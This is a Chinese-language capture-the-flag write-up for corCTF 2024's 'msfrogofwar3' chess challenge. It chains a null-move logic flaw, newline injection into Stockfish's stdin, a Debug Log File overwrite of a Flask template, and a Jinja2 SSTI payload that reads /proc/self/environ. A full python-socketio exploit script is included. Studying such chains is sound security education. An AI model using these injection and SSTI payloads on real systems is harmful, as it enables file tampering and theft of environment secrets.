# msfrogofwar3 Writeup

## 题目信息
- 比赛：corCTF 2024
- 类别：misc (tags: ssti, chess, stockfish)
- 分值：436
- 作者：strellic, quintec
- Solves: 4

## 题目概述

这是一个基于 Flask + Socket.IO 的在线国际象棋游戏。玩家（白方）需要在 15 步内将死 Stockfish（黑方）引擎才能获得 flag。

关键参数（`target/app.py`）：
- `TURN_LIMIT = 15`：最多 15 个 fullmove（即白方只有 14 步可走）
- `STOCKFISH_DEPTH = 21`：Stockfish 搜索深度 21（极强）
- `FLAG = os.environ.get("FLAG", "***REDACTED***")`：硬编码在代码里的是假 flag，真实 flag 在环境变量 `FLAG` 中

**重要：正常下棋不可能赢。** depth 21 的 Stockfish 不可战胜，15 步内更是天方夜谭。题目需要利用代码中的多个逻辑漏洞来实现 flag 获取。

## 环境信息
- 靶机地址：`http://target:8080`
- Flask + Flask-SocketIO (eventlet worker)，使用 `render_template('index.html')` 渲染首页
- Stockfish 通过 `stockfish` Python 库以子进程方式启动
- 依赖：`chess==1.10.0`（python-chess），`stockfish==3.28.0`，`Flask==3.0.3`，`Jinja2==3.1.4`

## 解题思路（共五步）

### 第一步：利用 null move 切换阵营（让 Stockfish 替你下白方）

**漏洞分析：**

`play_move` 方法中处理玩家走子的关键代码：

```python
def play_move(self, uci):
    if not self.player_turn:
        return
    if self.board.fullmove_number >= TURN_LIMIT:
        return

    self.player_turn = False  # ← 先把回合标记设为 False

    outcome = self.board.outcome()
    if outcome is None:
        try:
            move = chess.Move.from_uci(uci)
            if move:   # ← 关键！null move 是 falsy，整个验证块被跳过
                if move not in self.board.legal_moves:
                    self.player_turn = True
                    self.emit('state', self.get_player_state())
                    self.emit("chat", {"name": "System", "msg": "Illegal move"})
                    return
                self.board.push_uci(uci)
        except:
            ...
            return
    elif outcome.winner != chess.WHITE:
        ...
        return

    self.moves.append(uci)  # ← null move 被加入 moves 列表，但从未 push 到 board
```

python-chess 的 `Move.from_uci("0000")` 返回一个 **null move**（`cls.null()`），参见 [python-chess 源码](https://github.com/niklasf/python-chess/blob/master/chess/__init__.py)。null move 在 python-chess 中是 **falsy** 的（`bool(move)` 为 `False`），因此 `if move:` 条件为假，**整个合法性校验和 `push_uci` 都被跳过**。

但 `self.player_turn` 已经在前面被设为 `False`，而代码继续执行到 `self.moves.append("0000")`。

接着 Stockfish 重放 `self.moves`：
```python
for m in self.moves:
    if engine.is_move_correct(m):
        engine.make_moves_from_current_position([m])
```
`engine.is_move_correct("0000")` 返回 `False`（Stockfish 不认 null move），所以该 move 被跳过。Stockfish 引擎仍处于起始局面，**认为轮到白方走棋**，于是 Stockfish 替白方走了一步。这一步被 push 到 `self.board`，然后 `self.player_turn = True`。

**结果：玩家现在控制黑方，Stockfish 控制白方。** 玩家可以故意走烂棋让 Stockfish 将死自己（即白方将死黑方 = white wins）。

### 第二步：让白方（Stockfish）将死黑方，触发 win 分支

发送 null move 后，接着发送黑方的自毁走法（Fool's Mate 变体）：

```javascript
// 在浏览器 Console 中（WebSocket 已连接为 `socket`）
socket.emit('move', '0000')   // null move，切换阵营
socket.emit('move', 'f7f6')   // 黑方走 f7-f6
socket.emit('move', 'g7g5')   // 黑方走 g7-g5
```

Stockfish 走白方时会用 e2-e4, Qh5, Qxf7# 等方式快速将死黑方。当白方将死黑方时：

```python
if (outcome := self.board.outcome()) is not None:
    if outcome.termination == chess.Termination.CHECKMATE:
        if outcome.winner == chess.BLACK:
            self.emit("chat", {"name": "🐸", "msg": "Nice try... but not good enough 🐸"})
        else:  # white wins
            self.emit("chat", {"name": "🐸", "msg": "how??????"})
            self.emit("chat", {"name": "System", "msg": FLAG})  # ← 输出的是假 flag
```

此时 chat 中会显示假 flag `***REDACTED***`。**真实 flag 在环境变量 `FLAG` 中，需要进一步利用。**

### 第三步：利用 win 后的未校验 move 实现 Stockfish 命令注入

**漏洞分析：**

当游戏结束且白方获胜后，`self.board.outcome()` 不再是 `None`，且 `outcome.winner == chess.WHITE`。再看 `play_move` 的逻辑：

```python
outcome = self.board.outcome()
if outcome is None:
    # ... 走子校验（被跳过，因为 outcome 非 None）
    ...
elif outcome.winner != chess.WHITE:  # 白方赢了，此条件为 False
    self.emit("chat", {"name": "🐸", "msg": "you lost, bozo"})
    return

self.moves.append(uci)  # ← 直接 append，无任何校验！
```

当白方获胜后，玩家再发一个 move：
- `outcome is None` → False（游戏已结束）
- `outcome.winner != chess.WHITE` → False（白方赢了）
- 两个分支都不命中，**代码直接 fall through 到 `self.moves.append(uci)`**

这意味着**任意字符串**（不需要是合法 UCI 格式）都会被加入 `self.moves`，随后传给 Stockfish：

```python
for m in self.moves:
    if engine.is_move_correct(m):  # ← m 是我们控制的任意字符串
        engine.make_moves_from_current_position([m])
```

`stockfish` Python 库的 `is_move_correct` 实现（参见 [stockfish/models.py](https://github.com/zhelyabuzhsky/stockfish/blob/master/stockfish/models.py)）：

```python
def is_move_correct(self, move_value: str) -> bool:
    self._put(f"go depth 1 searchmoves {move_value}")
    ...

def _put(self, command: str) -> None:
    self._stockfish.stdin.write(f"{command}\n")  # ← 直接写入 stdin！
    self._stockfish.stdin.flush()
```

**`move_value` 被直接拼接进命令字符串并写入 Stockfish 进程的 stdin。** 如果 `move_value` 包含换行符 `\n`，就可以注入任意 UCI 命令。

因此，我们发送的 "move" 可以是：

```
a7a6\nsetoption name Debug Log File value templates/index.html\n{{ SSTI_PAYLOAD }}
```

Stockfish 会依次执行：
1. `go depth 1 searchmoves a7a6`（正常 go 命令）
2. `setoption name Debug Log File value templates/index.html`（设置调试日志文件路径）
3. `{{ SSTI_PAYLOAD }}`（无效命令，但会被记录到日志文件中）

### 第四步：利用 Stockfish 的 Debug Log File 实现（脏）任意文件写入

Stockfish 的 UCI 命令 `setoption name Debug Log File value <path>` 会让 Stockfish 把所有 I/O 通信写入指定文件（参见 [Stockfish UCI & Commands](https://github.com/official-stockfish/Stockfish/wiki/UCI-&-Commands)）。

但 Stockfish 源码（`src/misc.cpp`）中，每条日志行会被加上 `>>` 或 `<<` 前缀：

```cpp
int uflow() override { return log(buf->sbumpc(), ">> "); }
```

所以写入文件的内容**每行都会以 `>>` 或 `<<` 开头**，这是一种"脏"任意文件写（dirty arbitrary file write），无法直接写 Python/Bash 脚本（会语法错误）。

但 **HTML 对语法非常宽容**，`>>` 开头的行在 HTML 中不会导致致命错误。因此可以覆盖 `templates/index.html`。

### 第五步：Flask SSTI 读取环境变量获取真实 flag

Flask 的 `/` 路由使用 `render_template('index.html')`：

```python
@app.route('/')
def index_route():
    return render_template('index.html')
```

如果 `templates/index.html` 被覆盖为包含 Jinja2 模板语法的文件，访问 `/` 时 Flask 会执行其中的模板表达式（SSTI）。

**关键注意点：** Flask/Jinja2 会缓存已加载的模板。如果在覆盖 `index.html` **之前**已经访问过 `/`（加载了旧模板），新内容不会被执行。因此必须**直接通过 WebSocket 交互，全程不访问 `/`**，覆盖文件后再访问 `/` 触发 SSTI。

flag 在环境变量中，用以下 SSTI payload 读取 `/proc/self/environ`：

```
{{ request.__class__._load_form_data.__globals__.__builtins__.open("/proc/self/environ").read() }}
```

这会读取当前进程的所有环境变量（包括 `FLAG`），输出到页面。

## 完整 Exploit 脚本

使用 `python-socketio` 库直接通过 WebSocket 通信（不加载 index.html）：

```python
import socketio
import time

sio = socketio.Client()

moves = [
    '0000',  # null move：切换阵营，Stockfish 替白方
    'f7f6',  # 黑方自毁走法（Fool's Mate 变体）
    'g7g5',  # 黑方自毁走法
    # 第四步：win 后发送未校验 move，注入 Stockfish 命令 + SSTI payload
    'a7a6\nsetoption name Debug Log File value templates/index.html\n'
    '{{ request.__class__._load_form_data.__globals__.__builtins__.open("/proc/self/environ").read() }}'
]

@sio.event
def connect():
    print('connected')
    send_moves()

def send_moves():
    for move in moves:
        print(f"sending: {move[:40]}...")
        sio.emit('move', move)
        time.sleep(20)  # 等待 Stockfish 计算完成（每次 3 秒搜索 + 开销）
    sio.disconnect()

if __name__ == '__main__':
    # 不要先访问 http://target:8080/ ，否则 Flask 会缓存旧模板
    sio.connect('http://target:8080')
    sio.wait()
```

脚本执行完毕后，访问 `http://target:8080/` 即可在返回的页面中看到环境变量内容，其中包含 `FLAG=***REDACTED***`。

## 各步走法时序说明

| 步骤 | 发送的 move | 效果 |
|------|------------|------|
| 1 | `0000` | null move 切换阵营，Stockfish 走白方，玩家变黑方 |
| 2 | `f7f6` | 黑方走 f7f6（让白方有机会将死） |
| 3 | `g7g5` | 黑方走 g7g5，Stockfish 走白方完成将死 |
| 4 | `a7a6\nsetoption...\n{{ SSTI }}` | win 后未校验 move，注入 Stockfish 命令 + SSTI payload |

每步之间需等待 Stockfish 计算完毕（约 3-20 秒），否则后续 move 可能因 `player_turn=False` 被忽略。

## Flag

```
***REDACTED***
```

## 漏洞链总结

1. **Null move 逻辑漏洞**：`Move.from_uci("0000")` 返回 falsy 的 null move，跳过校验和 `push_uci`，但仍 append 到 `self.moves` → 阵营切换
2. **Win 后 fall-through 漏洞**：白方获胜后，`outcome.winner == WHITE` 导致 `elif` 分支不命中，任意字符串被 append 到 `self.moves` → 未校验输入
3. **Stockfish stdin 注入**：`is_move_correct` 直接拼接 move 字符串写入 stdin，换行符可注入 UCI 命令 → 命令注入
4. **Stockfish Debug Log File**：`setoption name Debug Log File value <path>` 实现脏任意文件写入（内容带 `>>`/`<<` 前缀）→ 覆盖 `templates/index.html`
5. **Flask SSTI**：`render_template('index.html')` 执行被覆盖的模板，Jinja2 表达式读取 `/proc/self/environ` → 获取真实 flag

## 参考 Writeup
- stuxf (作者之一): https://stuxf.dev/blog/msfrogofwar3/
- CTFtime writeup: https://ctftime.org/writeup/39391
- ky28059 gist: https://gist.github.com/ky28059/2f279fff831a5be3d6b5fbb8a6d86057